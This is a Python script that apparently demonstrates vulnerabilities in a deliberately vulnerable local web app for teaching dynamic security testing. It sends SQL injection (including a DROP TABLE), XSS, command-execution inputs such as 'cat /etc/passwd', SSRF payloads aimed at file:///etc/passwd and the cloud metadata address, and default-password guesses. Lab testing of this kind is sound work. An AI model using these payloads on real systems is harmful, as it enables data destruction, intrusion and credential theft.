#!/usr/bin/env python3
"""
Test script to demonstrate vulnerabilities in our vulnerable web application.
This script shows how DAST tools would discover and exploit these vulnerabilities.
"""

import requests
import json
import time
from typing import Dict, List

class VulnerabilityTester:
    """Test class to demonstrate vulnerabilities"""
    
    def __init__(self, base_url: str = "http://localhost:8080"):
        self.base_url = base_url
        self.session = requests.Session()
    
    def test_sql_injection(self) -> Dict:
        """Test SQL injection vulnerabilities"""
        print("🔍 Testing SQL Injection...")
        
        results = {
            "vulnerabilities": [],
            "successful_payloads": []
        }
        
        # SQL injection payloads
        payloads = [
            ("admin' --", "anything"),
            ("' OR '1'='1", "anything"),
            ("' UNION SELECT 1,2,3,4 --", "anything"),
            ("admin' OR 1=1 --", "anything"),
            ("'; DROP TABLE users; --", "anything")
        ]
        
        for username, password in payloads:
            try:
                response = self.session.post(
                    f"{self.base_url}/login",
                    data={"username": username, "password": password}
                )
                
                if "Login successful" in response.text:
                    results["successful_payloads"].append({
                        "payload": username,
                        "response": response.text,
                        "status_code": response.status_code
                    })
                    print(f"✅ SQL Injection successful with: {username}")
                
            except Exception as e:
                print(f"❌ Error testing SQL injection: {e}")
        
        return results
    
    def test_xss(self) -> Dict:
        """Test Cross-Site Scripting vulnerabilities"""
        print("🔍 Testing XSS...")
        
        results = {
            "vulnerabilities": [],
            "successful_payloads": []
        }
        
        # XSS payloads
        payloads = [
            "<script>alert('XSS')</script>",
            "<img src=x onerror=alert('XSS')>",
            "javascript:alert('XSS')",
            "<svg onload=alert('XSS')>",
            "';alert('XSS');//"
        ]
        
        # Test reflected XSS
        for payload in payloads:
            try:
                response = self.session.post(
                    f"{self.base_url}/api/reflected-xss",
                    data={"name": payload}
                )
                
                if payload in response.text:
                    results["successful_payloads"].append({
                        "type": "reflected_xss",
                        "payload": payload,
                        "response": response.text,
                        "status_code": response.status_code
                    })
                    print(f"✅ Reflected XSS successful with: {payload}")
                
            except Exception as e:
                print(f"❌ Error testing XSS: {e}")
        
        # Test stored XSS
        for payload in payloads[:2]:  # Test first 2 payloads
            try:
                response = self.session.post(
                    f"{self.base_url}/api/stored-xss",
                    data={"title": "Test", "content": payload}
                )
                
                if "Post created" in response.text:
                    results["successful_payloads"].append({
                        "type": "stored_xss",
                        "payload": payload,
                        "response": response.text,
                        "status_code": response.status_code
                    })
                    print(f"✅ Stored XSS successful with: {payload}")
                
            except Exception as e:
                print(f"❌ Error testing stored XSS: {e}")
        
        return results
    
    def test_rce(self) -> Dict:
        """Test Remote Code Execution vulnerabilities"""
        print("🔍 Testing RCE...")
        
        results = {
            "vulnerabilities": [],
            "successful_payloads": []
        }
        
        # RCE payloads
        payloads = [
            "whoami",
            "ls -la",
            "pwd",
            "id",
            "uname -a",
            "cat /etc/passwd"
        ]
        
        for payload in payloads:
            try:
                response = self.session.post(
                    f"{self.base_url}/api/execute",
                    data={"command": payload}
                )
                
                if response.status_code == 200:
                    data = response.json()
                    if data.get("output") or data.get("error"):
                        results["successful_payloads"].append({
                            "payload": payload,
                            "output": data.get("output", ""),
                            "error": data.get("error", ""),
                            "status_code": response.status_code
                        })
                        print(f"✅ RCE successful with: {payload}")
                
            except Exception as e:
                print(f"❌ Error testing RCE: {e}")
        
        return results
    
    def test_information_disclosure(self) -> Dict:
        """Test information disclosure vulnerabilities"""
        print("🔍 Testing Information Disclosure...")
        
        results = {
            "vulnerabilities": [],
            "exposed_data": []
        }
        
        # Test endpoints that might expose sensitive information
        endpoints = [
            "/api/config",
            "/api/users",
            "/api/sensitive-data"
        ]
        
        for endpoint in endpoints:
            try:
                response = self.session.get(f"{self.base_url}{endpoint}")
                
                if response.status_code == 200:
                    data = response.json()
                    results["exposed_data"].append({
                        "endpoint": endpoint,
                        "data": data,
                        "status_code": response.status_code
                    })
                    print(f"✅ Information disclosure at: {endpoint}")
                
            except Exception as e:
                print(f"❌ Error testing information disclosure: {e}")
        
        return results
    
    def test_idor(self) -> Dict:
        """Test Insecure Direct Object Reference vulnerabilities"""
        print("🔍 Testing IDOR...")
        
        results = {
            "vulnerabilities": [],
            "accessible_resources": []
        }
        
        # Test user access
        user_ids = [1, 2, 999, 1000]
        
        for user_id in user_ids:
            try:
                response = self.session.get(f"{self.base_url}/user/{user_id}")
                
                if response.status_code == 200:
                    data = response.json()
                    if "error" not in data:
                        results["accessible_resources"].append({
                            "user_id": user_id,
                            "data": data,
                            "status_code": response.status_code
                        })
                        print(f"✅ IDOR - accessible user: {user_id}")
                
            except Exception as e:
                print(f"❌ Error testing IDOR: {e}")
        
        return results
    
    def test_weak_authentication(self) -> Dict:
        """Test weak authentication vulnerabilities"""
        print("🔍 Testing Weak Authentication...")
        
        results = {
            "vulnerabilities": [],
            "successful_bypasses": []
        }
        
        # Test weak authentication
        weak_creds = [
            ("admin", "admin"),
            ("admin", "password"),
            ("admin", "123456"),
            ("user", "user"),
            ("test", "test")
        ]
        
        for username, password in weak_creds:
            try:
                response = self.session.get(
                    f"{self.base_url}/api/weak-auth",
                    params={"username": username, "password": password}
                )
                
                if response.status_code == 200:
                    data = response.json()
                    if data.get("authenticated"):
                        results["successful_bypasses"].append({
                            "username": username,
                            "password": password,
                            "data": data,
                            "status_code": response.status_code
                        })
                        print(f"✅ Weak auth bypass with: {username}:{password}")
                
            except Exception as e:
                print(f"❌ Error testing weak authentication: {e}")
        
        return results
    
    def test_ssrf(self) -> Dict:
        """Test Server-Side Request Forgery vulnerabilities"""
        print("🔍 Testing SSRF...")
        
        results = {
            "vulnerabilities": [],
            "successful_requests": []
        }
        
        # SSRF payloads
        payloads = [
            "http://httpbin.org/get",
            "http://httpbin.org/status/200",
            "http://httpbin.org/json",
            "file:///etc/passwd",
            "http://169.254.169.254/latest/meta-data/"
        ]
        
        for payload in payloads:
            try:
                response = self.session.get(
                    f"{self.base_url}/api/ssrf",
                    params={"url": payload}
                )
                
                if response.status_code == 200:
                    data = response.json()
                    if data.get("content") or data.get("status"):
                        results["successful_requests"].append({
                            "payload": payload,
                            "data": data,
                            "status_code": response.status_code
                        })
                        print(f"✅ SSRF successful with: {payload}")
                
            except Exception as e:
                print(f"❌ Error testing SSRF: {e}")
        
        return results
    
    def run_all_tests(self) -> Dict:
        """Run all vulnerability tests"""
        print("🚀 Starting comprehensive vulnerability testing...")
        print("=" * 60)
        
        all_results = {
            "sql_injection": self.test_sql_injection(),
            "xss": self.test_xss(),
            "rce": self.test_rce(),
            "information_disclosure": self.test_information_disclosure(),
            "idor": self.test_idor(),
            "weak_authentication": self.test_weak_authentication(),
            "ssrf": self.test_ssrf()
        }
        
        # Summary
        total_vulnerabilities = sum(
            len(result.get("successful_payloads", [])) + 
            len(result.get("exposed_data", [])) + 
            len(result.get("accessible_resources", [])) + 
            len(result.get("successful_bypasses", [])) + 
            len(result.get("successful_requests", []))
            for result in all_results.values()
        )
        
        print("\n📊 Vulnerability Test Summary")
        print("=" * 40)
        print(f"Total vulnerabilities found: {total_vulnerabilities}")
        
        for test_name, result in all_results.items():
            count = (
                len(result.get("successful_payloads", [])) + 
                len(result.get("exposed_data", [])) + 
                len(result.get("accessible_resources", [])) + 
                len(result.get("successful_bypasses", [])) + 
                len(result.get("successful_requests", []))
            )
            if count > 0:
                print(f"✅ {test_name.replace('_', ' ').title()}: {count} vulnerabilities")
        
        return all_results

def main():
    """Main function to run vulnerability tests"""
    
    # Check if the application is running
    try:
        response = requests.get("http://localhost:8080", timeout=5)
        if response.status_code != 200:
            print("❌ Application not accessible. Please start the app first:")
            print("   python app.py")
            return
    except requests.exceptions.RequestException:
        print("❌ Application not running. Please start the app first:")
        print("   python app.py")
        return
    
    # Run tests
    tester = VulnerabilityTester()
    results = tester.run_all_tests()
    
    # Save results
    with open("vulnerability_test_results.json", "w") as f:
        json.dump(results, f, indent=2)
    
    print(f"\n📄 Detailed results saved to: vulnerability_test_results.json")
    print("🎯 These results demonstrate what DAST tools like ZAP would discover!")

if __name__ == "__main__":
    main() 